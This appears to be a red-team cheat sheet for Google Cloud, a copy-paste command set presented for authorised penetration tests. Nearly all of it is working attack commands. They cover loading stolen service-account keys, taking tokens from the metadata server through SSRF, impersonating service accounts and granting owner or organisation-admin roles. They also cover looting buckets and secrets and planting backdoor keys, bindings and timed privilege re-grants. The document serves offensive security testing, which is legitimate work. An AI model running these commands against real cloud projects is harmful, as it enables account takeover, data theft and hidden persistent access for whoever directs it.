# GCP Offensive Command Arsenal — `godmode-gcp`

Exhaustive, copy-paste command set for authorized Google Cloud red-team / pentest engagements. `SKILL.md` carries the curated path and methodology; this file is the long tail — pick by the identity you hold and the edge you found. Replace `<...>` placeholders. Prefer short-lived impersonation tokens over downloaded SA keys.

Legend: 🔴 = writes/modifies the project/org (gate, authorize, revert). Everything else is read-only.

---

## 0. Setup & identity

```bash
gcloud auth list                                   # active account (user or SA)
gcloud config list                                 # project, region, zone
gcloud auth activate-service-account --key-file=key.json    # load a stolen SA key
gcloud config set project <project>
# Decode a SA key JSON offline: client_email + private_key_id tell you which SA / which key
```

---

## 1. Identity & permission enumeration

```bash
gcloud projects list                                           # projects visible to this identity
gcloud projects get-iam-policy <project> --format=json         # who has what on the project
gcloud iam service-accounts list --project <project>
gcloud iam service-accounts get-iam-policy <sa_email>          # who can impersonate THIS SA (the key question)
gcloud iam service-accounts keys list --iam-account <sa_email>
gcloud iam roles list --project <project>                      # custom roles (often over-broad)
gcloud iam roles describe <role> --project <project>
gcloud projects get-ancestors <project>                        # project -> folder -> org chain
# list-testable-permissions = permissions APPLICABLE to the resource (all possible), NOT what you hold:
gcloud iam list-testable-permissions //cloudresourcemanager.googleapis.com/projects/<project>
# testIamPermissions = exactly what YOU can do (the precise "can I?" oracle) — gcloud wrapper:
gcloud projects test-iam-permissions <project> --permissions=iam.serviceAccounts.actAs,resourcemanager.projects.setIamPolicy
# or the raw REST call:
curl -s -H "Authorization: Bearer $(gcloud auth print-access-token)" \
  -X POST "https://cloudresourcemanager.googleapis.com/v1/projects/<project>:testIamPermissions" \
  -H "Content-Type: application/json" \
  -d '{"permissions":["iam.serviceAccounts.getAccessToken","iam.serviceAccounts.actAs","resourcemanager.projects.setIamPolicy"]}'
# Org / folder structure
gcloud organizations list
gcloud resource-manager folders list --organization <org_id>
gcloud organizations get-iam-policy <org_id>                   # org-level bindings = crown jewels
```

Automated:
```bash
scout gcp --service-account key.json          # ScoutSuite posture report
cloudfox gcp --project <project> all          # BishopFox CloudFox (where GCP supported)
# Rhino's gcp_enum / GCP IAM privesc scanner, and Hayat/gcploit-style tooling for impersonation graphs
```

---

## 2. Metadata server (GCE SSRF → SA OAuth token)

```bash
# Required header: Metadata-Flavor: Google (bare header-less SSRF fails)
H='-H Metadata-Flavor:Google'
M=http://metadata.google.internal/computeMetadata/v1
curl -s $H "$M/instance/service-accounts/default/token"          # OAuth access token for attached SA
curl -s $H "$M/instance/service-accounts/default/scopes"         # OAuth scopes cap (power = SA roles ∩ scopes)
curl -s $H "$M/instance/service-accounts/default/email"
curl -s $H "$M/instance/service-accounts/default/identity?audience=https://example.com"   # OIDC id-token
curl -s $H "$M/instance/attributes/?recursive=true"              # startup/shutdown scripts — frequent secrets
curl -s $H "$M/project/project-id"
curl -s $H "$M/project/attributes/?recursive=true"               # project-wide SSH keys / metadata
# Use the token:
curl -s -H "Authorization: Bearer <TOKEN>" \
  "https://cloudresourcemanager.googleapis.com/v1/projects/<project>:getIamPolicy" -X POST
```

Alternate metadata hostnames/encodings for SSRF allowlist evasion are in [`bypasses.md`](bypasses.md).

---

## 3. Service-account impersonation (the core privesc)

```bash
# Direct: mint an access token AS the target SA (roles/iam.serviceAccountTokenCreator or the perm)
gcloud auth print-access-token --impersonate-service-account=<target_sa>
# Run ANY gcloud command as the SA:
gcloud <command> --impersonate-service-account=<target_sa>
# Via the IAM Credentials API (scriptable, picks the exact permission):
curl -s -H "Authorization: Bearer $(gcloud auth print-access-token)" \
  -X POST "https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/<target_sa>:generateAccessToken" \
  -H "Content-Type: application/json" \
  -d '{"scope":["https://www.googleapis.com/auth/cloud-platform"]}'
# signJwt (works when getAccessToken is denied): sign a JWT as the SA, exchange at the token endpoint
curl -s -H "Authorization: Bearer $(gcloud auth print-access-token)" \
  -X POST "https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/<target_sa>:signJwt" \
  -H "Content-Type: application/json" -d '{"payload":"{\"iss\":\"<target_sa>\",\"sub\":\"<target_sa>\",\"aud\":\"https://oauth2.googleapis.com/token\",\"scope\":\"https://www.googleapis.com/auth/cloud-platform\"}"}'
# signBlob: sign arbitrary bytes as the SA -> forge assertions
# :generateIdToken  -> OIDC identity token as the SA
# implicitDelegation: chain SA_A -> SA_B -> SA_C token via delegates=[] in generateAccessToken
```

Token-generation permissions, most→least direct: `getAccessToken` > `signJwt` > `signBlob` > `implicitDelegation` > `getOpenIdToken`. Don't stop at `getAccessToken` being denied — try the others.

```bash
# Persistent creds (gate — prefer tokens): mint a downloadable key for the target SA 🔴
gcloud iam service-accounts keys create key.json --iam-account=<target_sa>
```

---

## 4. `actAs` + resource creation (PassRole-equivalent)

`iam.serviceAccounts.actAs` + a create/deploy permission on a compute service lets you run code as a privileged SA. One without the other is a dead end.

```bash
# GCE: instance running AS a priv SA, startup script exfils its own token 🔴
gcloud compute instances create pwn-vm --service-account=<priv_sa> --scopes=cloud-platform \
  --metadata startup-script='#!/bin/bash
    curl -s -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token'
# Cloud Functions (gen2) with a priv runtime SA 🔴
gcloud functions deploy f --runtime=python312 --trigger-http --allow-unauthenticated \
  --service-account=<priv_sa> --entry-point=h --source=.
# Cloud Run with a priv SA 🔴
gcloud run deploy svc --image=<img> --service-account=<priv_sa> --region=<r>
# Dataproc / Composer / Cloud Build / Deployment Manager — all run as an SA you can attach:
gcloud dataproc clusters create c --service-account=<priv_sa> --region=<r> 🔴
gcloud builds submit --config=cloudbuild.yaml .                     # runs as the Cloud Build SA 🔴
# Deployment Manager: deploymentmanager.deployments.create runs as the Google APIs SA (Rhino path) 🔴
gcloud deployment-manager deployments create d --config=dm.yaml
```

### Named service-to-service privesc (verified, dated)
- **ConfusedFunction** (Tenable TRA-2024-20): deploying a Cloud Function spins up a Cloud Build instance carrying the **default Cloud Build SA** — abuse that intermediate SA's broad permissions.
- **ConfusedComposer** (Tenable TRA-2025-03, Google fixed **Apr 13 2025**): a Composer env PyPI install reached a privileged SA via Cloud Build's metadata; variant of ConfusedFunction.
- **ImageRunner** (Cloud Run; Google change rolled out **Jan 28 2025**): previously you could point a Cloud Run service at an arbitrary image the service's SA could pull — now the *creating principal* must have image-pull permission.
- **Eventarc → Service Agent via Pipelines** (Tenable TRA-2026-15, 2026): escalation reaching a service agent through Eventarc Pipelines — verify the advisory before relying on specifics.

---

## 5. IAM policy & custom-role abuse 🔴

```bash
# setIamPolicy on a project/SA/resource -> grant yourself (or a controlled SA) more
gcloud projects add-iam-policy-binding <project> \
  --member="serviceAccount:<my_sa>" --role="roles/owner"        # resourcemanager.projects.setIamPolicy
# Grant yourself token-creator over a juicy SA (then impersonate):
gcloud iam service-accounts add-iam-policy-binding <priv_sa> \
  --member="user:<me>" --role="roles/iam.serviceAccountTokenCreator"
# Edit an over-broad CUSTOM role you can update (iam.roles.update) that's widely assigned:
gcloud iam roles update <role> --project <project> --add-permissions=resourcemanager.projects.setIamPolicy
# Create a new all-powerful custom role (iam.roles.create) and bind it:
gcloud iam roles create pwn --project <project> --permissions=resourcemanager.projects.setIamPolicy
```

---

## 6. Data & secret looting

```bash
# Cloud Storage
gsutil ls                                                       # buckets
gsutil ls -r gs://<bucket>                                      # objects
gsutil iam get gs://<bucket>                                    # allUsers/allAuthenticatedUsers bindings?
gsutil cp gs://<bucket>/<obj> .
python3 gcpbucketbrute.py -k <keyword> -u                       # anonymous name-guessing (Rhino GCPBucketBrute)
# Secret Manager
gcloud secrets list
gcloud secrets versions access latest --secret=<name>
# Compute/project SSH keys, Cloud SQL, GKE, BigQuery
gcloud compute project-info describe --format='value(commonInstanceMetadata)'
gcloud container clusters get-credentials <cluster> --region <r>    # then kubectl as the node/WI SA
bq query --use_legacy_sql=false 'SELECT ...'                        # if BigQuery data access
```

---

## 7. Project → folder → organization pivots

```bash
# Hierarchy: org/folder bindings are inherited by all projects beneath — the endgame
gcloud organizations get-iam-policy <org_id>
gcloud resource-manager folders get-iam-policy <folder_id>
# An SA with folder/org bindings outranks any project-local one. Endgame roles:
#   roles/resourcemanager.organizationAdmin, roles/owner at org, roles/iam.securityAdmin at org
gcloud organizations add-iam-policy-binding <org_id> \
  --member="serviceAccount:<my_sa>" --role="roles/resourcemanager.organizationAdmin"   # GATE 🔴
```

---

## 8. Persistence capability (gate — authorized, reversible, removed) 🔴

Document the capability; prefer a clearly-named artifact you delete:
```bash
# Extra SA key (persistent cred)
gcloud iam service-accounts keys create bd.json --iam-account=<sa>
# Backdoor binding granting a controlled principal token-creator / owner
# Cloud Function / Scheduler that re-grants privileges on a timer (resurrection)
# Project metadata SSH key for host access
# org-policy / audit-log tampering (HIGH-RISK, usually out of scope) -> report as capability, don't execute
```

Always: record every key/binding/resource created, delete at teardown, list in the report.

---

## 9. Workload Identity Federation (keyless, cross-cloud)

```bash
# WIF lets an external OIDC identity (GitHub Actions, AWS, k8s) impersonate a GCP SA.
# A loose attribute mapping/condition on a pool provider = the GCP equivalent of a missing OIDC sub.
gcloud iam workload-identity-pools list --location=global --project=<project>
gcloud iam workload-identity-pools providers list --workload-identity-pool=<pool> --location=global
# Exploitation parallels AWS OIDC trust abuse — see godmode-cloud-privesc.
```
